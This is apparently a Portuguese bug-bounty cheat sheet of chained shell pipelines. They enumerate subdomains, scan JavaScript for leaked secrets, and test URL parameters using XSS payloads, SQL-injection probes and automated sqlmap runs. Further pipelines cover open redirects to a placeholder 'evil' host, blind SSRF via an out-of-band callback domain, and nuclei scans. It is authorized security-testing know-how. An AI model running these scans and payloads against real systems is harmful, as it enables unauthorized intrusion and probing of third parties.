# Comandos encadeados

Comandos prontos combinando as ferramentas do kit. Rode dentro do WSL/Ubuntu (`wsl` no terminal): pipelines com `|` funcionam muito melhor em bash do que no cmd do Windows, e é lá que está o kit completo (inclusive `puredns`/`massdns`).

**Use só em alvos dentro do escopo autorizado.** Troque `$domain` pelo alvo real antes de rodar.

```bash
domain=exemplo.com   # defina uma vez, visto que os comandos abaixo reaproveitam essa variavel
```

## 1. Enumeração de subdomínios (3 fontes + dedupe)

Junta subfinder, amass e findomain, remove duplicado com `anew`:

```bash
(subfinder -d $domain -silent; amass enum -passive -d $domain -silent; findomain -t $domain -q) | anew subs_$domain.txt
```

## 2. Brute-force de DNS (o motivo de termos montado o WSL)

Pega o que não aparece nas fontes passivas, usando wordlist + resolvers:

```bash
puredns bruteforce ~/wordlists/subdomains-top1million-20000.txt $domain -r ~/resolvers.txt | anew subs_$domain.txt
```

## 3. Quem está vivo (httpx)

```bash
cat subs_$domain.txt | httpx -silent -title -tech-detect -status-code -o vivos_$domain.txt
```

## 4. Screenshot de tudo que está vivo (gowitness)

```bash
cat vivos_$domain.txt | awk '{print $1}' > hosts_screenshot_$domain.txt
gowitness scan file -f hosts_screenshot_$domain.txt
```

> gowitness v3 mudou a sintaxe do CLI varias vezes. Confira com `gowitness scan file --help` antes de confiar nesse comando aqui.

## 5. Portas abertas nos hosts vivos (naabu)

```bash
cat vivos_$domain.txt | awk '{print $1}' | sed 's#https\?://##' | naabu -silent -top-ports 100 -o portas_$domain.txt
```

## 6. Coleta de URLs (katana + gau + waybackurls, tudo deduplicado)

```bash
cat vivos_$domain.txt | awk '{print $1}' > hosts_$domain.txt
katana -list hosts_$domain.txt -silent -d 3 -jc | anew urls_$domain.txt
cat hosts_$domain.txt | gau --subs | anew urls_$domain.txt
cat hosts_$domain.txt | waybackurls | anew urls_$domain.txt
```

## 7. JS: extrair, baixar e procurar segredo vazado (subjs + trufflehog)

```bash
cat urls_$domain.txt | grep '\.js$' | anew js_$domain.txt
cat hosts_$domain.txt | subjs | anew js_$domain.txt

mkdir -p js_files_$domain
i=0
while read -r u; do i=$((i+1)); curl -s "$u" -o "js_files_$domain/$i.js"; done < js_$domain.txt

trufflehog filesystem "js_files_$domain" --no-update -j > segredos_$domain.json
```

## 8. Separar parâmetros suspeitos por tipo (gf)

```bash
grep '=' urls_$domain.txt | anew params_$domain.txt
cat params_$domain.txt | gf xss      > candidatos_xss_$domain.txt
cat params_$domain.txt | gf sqli     > candidatos_sqli_$domain.txt
cat params_$domain.txt | gf ssrf     > candidatos_ssrf_$domain.txt
cat params_$domain.txt | gf redirect > candidatos_redirect_$domain.txt
cat params_$domain.txt | gf idor     > candidatos_idor_$domain.txt
```

## 9. Testar os candidatos a XSS (injeção + filtra quem respondeu 200)

Isso só mostra quem refletiu o payload de volta, ainda precisa confirmar manualmente (ver no navegador/Burp) antes de reportar:

```bash
cat candidatos_xss_$domain.txt | qsreplace '"><svg onload=confirm(1)>' | httpx -silent -mc 200 -o possivel_xss_$domain.txt
```

## 10. Testar os candidatos a SQLi (assinatura de erro na resposta)

```bash
cat candidatos_sqli_$domain.txt | qsreplace "'" | httpx -silent -store-response-dir resp_sqli_$domain -threads 50
grep -l -i "sql syntax\|mysql_fetch\|ORA-01756\|PostgreSQL.*ERROR\|SQLite.*error" -r resp_sqli_$domain
```

## 11. Rodar sqlmap nos candidatos de SQLi

```bash
python3 ~/sqlmap/sqlmap.py -m candidatos_sqli_$domain.txt --batch --random-agent --level 1
```

## 12. Testar Open Redirect

```bash
cat candidatos_redirect_$domain.txt | qsreplace "https://evil-exemplo-controlado-por-voce.com" | httpx -silent -location 301,302 -o possivel_redirect_$domain.txt
```

## 13. Testar SSRF/XSS cego com interactsh (out-of-band)

```bash
interactsh-client -v
# ele mostra um dominio tipo abc123.oast.fun — use esse dominio nos payloads:
cat candidatos_ssrf_$domain.txt | qsreplace "http://SEU-ID-AQUI.oast.fun" | httpx -silent
# volte pro terminal do interactsh-client: se o alvo for vulneravel a SSRF cego, a requisicao aparece ali
```

## 14. Nuclei nos hosts vivos (severidade média+)

```bash
nuclei -l vivos_$domain.txt -t ~/nuclei-templates -severity medium,high,critical -rl 50 -o nuclei_$domain.txt
```

## 15. Checar subdomain takeover (templates do nuclei)

```bash
nuclei -l subs_$domain.txt -t ~/nuclei-templates/http/takeovers/ -silent -o possivel_takeover_$domain.txt
```

## 16. Puxar escopo de programas direto do bounty-targets-data (atualizado todo dia)

Dataset mantido pela comunidade com o escopo público de HackerOne/Bugcrowd/Intigriti/YesWeHack, útil pra achar o domínio exato do programa sem copiar manualmente do site:

```bash
curl -s https://raw.githubusercontent.com/arkadiyt/bounty-targets-data/main/data/hackerone_data.json \
  | jq -r '.[] | select(.targets.in_scope != null) | .targets.in_scope[] | select(.asset_type=="URL" or .asset_type=="WILDCARD") | .asset_identifier' \
  | grep -i "$domain"
```

## 17. Tudo em cadeia, um comando só (recon rápido fim-a-fim)

Versão compacta combinando os passos 1, 3, 6 e 8 num pipeline só, do jeito que o repositório original gostava de fazer:

```bash
subfinder -d $domain -silent | anew subs.txt \
  && httpx -l subs.txt -silent | anew vivos.txt \
  && cat vivos.txt | awk '{print $1}' | katana -silent -d 2 -jc | tee urls.txt \
  | grep '=' | gf xss | qsreplace '"><svg onload=confirm(1)>' | httpx -silent -mc 200
```

---

## Do lado Windows (sem precisar do WSL)

Os três scripts já prontos cobrem o essencial sem pipeline manual:
- `recon.bat dominio.com`
- `jsrecon.bat https://dominio.com`
- `params.bat dominio.com`

Os comandos acima são pra quando você quiser montar sua própria combinação, igual o repositório original fazia.
